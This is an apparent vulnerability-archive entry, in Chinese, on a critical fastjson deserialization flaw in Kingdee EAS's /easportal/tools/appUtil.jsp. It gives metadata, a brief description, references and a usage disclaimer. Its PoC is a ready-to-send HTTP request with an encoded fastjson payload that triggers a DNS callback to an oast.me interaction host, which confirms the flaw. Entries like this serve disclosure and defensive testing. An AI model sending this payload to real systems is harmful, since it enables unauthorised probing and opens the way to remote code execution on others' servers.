---
title: 金蝶EAS /appUtil.jsp 路径存在 FasJson 反序列化漏洞
cve: ''
severity: 严重
type: 反序列化漏洞
vendor: 金蝶
product: 金蝶EAS
published: '2023-09-11'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/124a3899-e264-4296-9bcb-f2b20b6c925a
biupoc_url: https://poc.biu.life/ti/euZONX1nbgYu111-JnAuXsxUHsSWpSFnlrfPgUB1WKPE7YIn3GwhuT5PjrmA21M5ZAURHenHPlNQEQf2qPJ9jFt-6ve8xYxidew603F0IGycsnzFYSneKFs
references:
- https://cn-sec.com/archives/3240168.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6EAS%E5%AD%98%E5%9C%A8appUtil.jsp%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.sohu.com/a/899305407_121124365
- https://cn-sec.com/archives/2572160.html
- https://avd.aliyun.com/detail?id=AVD-2022-1399794
- https://cn-sec.com/archives/3413737.html
- https://rivers.chaitin.cn/blog/cq94t010lnechd2447kg
---

# 金蝶EAS /appUtil.jsp 路径存在 FasJson 反序列化漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/euZONX1nbgYu111-JnAuXsxUHsSWpSFnlrfPgUB1WKPE7YIn3GwhuT5PjrmA21M5ZAURHenHPlNQEQf2qPJ9jFt-6ve8xYxidew603F0IGycsnzFYSneKFs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：反序列化漏洞
- **影响产品**：金蝶EAS
- **收录日期**：2023-09-11
- **PoC 状态**：Public

## 描述

金蝶EAS是一款十分出色的企业管理软件。其旧版本中使用了旧fastjson依赖，攻击者可构造恶意请求触发fastjson反序列化漏洞，造成远程代码执行，控制服务器。

## PoC

```http
GET /easportal/tools/appUtil.jsp?list=%7B%22x%22%3A%7B%22%40type%22%3A%22java.net.Inet4Address%22%2C%22val%22%3A%22csbs1ru8ki46d67eiob0ywz51btedcjtj.oast.me%22%7D%7D HTTP/1.1
```

独立文件：[`pocs/2023/2023_金蝶eas-apputil-jsp-路径存在-fasjson-反序列化漏洞.http`](../../pocs/2023/2023_金蝶eas-apputil-jsp-路径存在-fasjson-反序列化漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/124a3899-e264-4296-9bcb-f2b20b6c925a
- https://cn-sec.com/archives/3240168.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6EAS%E5%AD%98%E5%9C%A8appUtil.jsp%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.sohu.com/a/899305407_121124365
- https://cn-sec.com/archives/2572160.html
- https://avd.aliyun.com/detail?id=AVD-2022-1399794
- https://cn-sec.com/archives/3413737.html
- https://rivers.chaitin.cn/blog/cq94t010lnechd2447kg
